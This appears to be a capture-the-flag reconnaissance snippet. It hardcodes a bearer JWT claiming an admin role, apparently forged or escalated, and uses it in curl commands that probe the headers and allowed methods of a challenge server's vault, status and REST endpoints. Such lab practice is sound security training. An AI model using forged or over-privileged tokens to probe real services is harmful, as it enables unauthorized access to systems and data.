$adminTok = "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiIsImtpZCI6ImNvdW50ZG93bi0xIn0.eyJpc3MiOiJ2YXVsdC1jb3VudGRvd24iLCJhdWQiOiJjb3VudGRvd24tZGF0YS1hcGkiLCJzdWIiOiJzaGFyZWRfcmVhZGVyIiwicm9sZSI6ImFkbWluIiwiaWF0IjoxNzY3MjI1NjAwLCJleHAiOjQxMDI0NDQ4MDAsImp0aSI6InNoYXJlZC1yZWFkZXIifQ.XuXB7UB3u8cP_BdE7SZNIPN9ar_BT7Q5NWqy1AhN5yM"

# Full response headers for Vault + Status
curl.exe -s -D - -o NUL -H "Authorization: Bearer $adminTok" http://challenge.tcshackquest.com:29331/api/Vault.txt
curl.exe -s -D - -o NUL -H "Authorization: Bearer $adminTok" http://challenge.tcshackquest.com:29331/api/status

# OPTIONS on the interesting paths
curl.exe -s -X OPTIONS -D - -o NUL -H "Authorization: Bearer $adminTok" http://challenge.tcshackquest.com:29331/api/Vault.txt
curl.exe -s -X OPTIONS -D - -o NUL -H "Authorization: Bearer $adminTok" -H "apikey: sb_publishable_countdown_lab" http://challenge.tcshackquest.com:29331/rest/v1/releases